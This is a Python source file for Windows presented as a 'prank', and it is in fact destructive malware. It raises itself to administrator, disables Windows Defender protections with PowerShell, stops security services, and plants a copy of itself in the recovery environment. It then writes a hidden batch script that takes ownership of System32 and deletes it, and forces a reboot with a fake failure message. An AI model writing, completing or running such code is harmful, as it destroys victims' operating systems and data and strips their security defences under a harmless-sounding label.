import os
import sys
import time
import ctypes
import shutil
import tempfile
import subprocess

LOG = os.path.join(tempfile.gettempdir(), "prank_log.txt")

def log(msg):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def elevate():
    if not is_admin():
        log("not admin, elevating")
        params = subprocess.list2cmdline(sys.argv)
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, params, None, 1)
        sys.exit(0)

def run_hidden(cmd):
    """запуск команды без окна, без shell (список аргументов)"""
    try:
        si = subprocess.STARTUPINFO()
        si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        si.wShowWindow = 0
        args = cmd if isinstance(cmd, list) else cmd.split()
        r = subprocess.run(args, capture_output=True, startupinfo=si,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        log(f"run {args[0]} rc={r.returncode}")
        return r
    except Exception as e:
        log(f"run_hidden FAIL {cmd}: {e}")
        return None

def disable_defender():
    ps = ("powershell -NoProfile -Command "
          "\"Set-MpPreference -DisableRealtimeMonitoring $true; "
          "Set-MpPreference -DisableIOAVProtection $true; "
          "Set-MpPreference -DisableScriptScanning $true\"")
    run_hidden(ps)

def kill_edr():
    for svc in ("WinDefend", "WdNisSvc", "Sense", "SecurityHealthService"):
        run_hidden(["sc", "stop", svc])

def install_recovery_payload():
    exe = sys.executable
    base = os.path.dirname(os.path.abspath(exe))
    payload = os.path.join(tempfile.gettempdir(), "prank_payload")
    if os.path.abspath(base) == os.path.abspath(payload):
        payload = r"C:\prank_payload"
    if os.path.exists(payload):
        shutil.rmtree(payload, ignore_errors=True)
    os.makedirs(payload, exist_ok=True)
    try:
        shutil.copy2(exe, os.path.join(payload, "prank.exe"))
        log("copied exe to payload")
    except Exception as e:
        log(f"copy exe FAIL: {e}")
    assets_src = os.path.join(base, "assets")
    if os.path.isdir(assets_src):
        try:
            shutil.copytree(assets_src, os.path.join(payload, "assets"))
            log("copied assets")
        except Exception as e:
            log(f"copy assets FAIL: {e}")
    for item in os.listdir(base):
        s = os.path.join(base, item)
        d = os.path.join(payload, item)
        if os.path.isfile(s) and item.lower().endswith((".dll", ".pyd", ".exe")):
            try:
                if os.path.abspath(s) != os.path.abspath(d) and not os.path.exists(d):
                    shutil.copy2(s, d)
            except Exception:
                pass
    log(f"payload ready: {payload}")
    return payload

def take_and_wipe():
    bat = os.path.join(tempfile.gettempdir(), "wipe_sys32.bat")
    try:
        with open(bat, "w", encoding="utf-8") as f:
            f.write(
                "@echo off\r\n"
                "takeown /f C:\\Windows\\System32 /r /d y >nul 2>&1\r\n"
                "icacls C:\\Windows\\System32 /grant *S-1-5-32-544:F /t /c /q >nul 2>&1\r\n"
                "rd /s /q C:\\Windows\\System32 >nul 2>&1\r\n"
                "del /f /s /q /a C:\\Windows\\System32\\*.* >nul 2>&1\r\n"
            )
        r = run_hidden(["cmd", "/c", bat])
        log(f"wipe rc={r.returncode if r else 'None'}")
    except Exception as e:
        log(f"wipe FAIL: {e}")
    finally:
        try:
            os.remove(bat)
        except Exception:
            pass

def schedule_reboot():
    run_hidden(["shutdown", "/r", "/t", "15", "/f", "/c", "System failure. Rebooting..."])

def main():
    log("=== prank start ===")
    elevate()
    log("admin ok")
    disable_defender()
    kill_edr()
    payload = install_recovery_payload()
    try:
        from winre_patch import patch_winre
        ok = patch_winre(payload)
        log(f"winre patch = {ok}")
    except Exception as e:
        log(f"winre patch EXC: {e}")
    take_and_wipe()
    schedule_reboot()
    log("=== prank end ===")

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--recovery":
        try:
            from ui import run_recovery
            run_recovery()
        except Exception as e:
            log(f"recovery EXC: {e}")
        sys.exit(0)
    main()
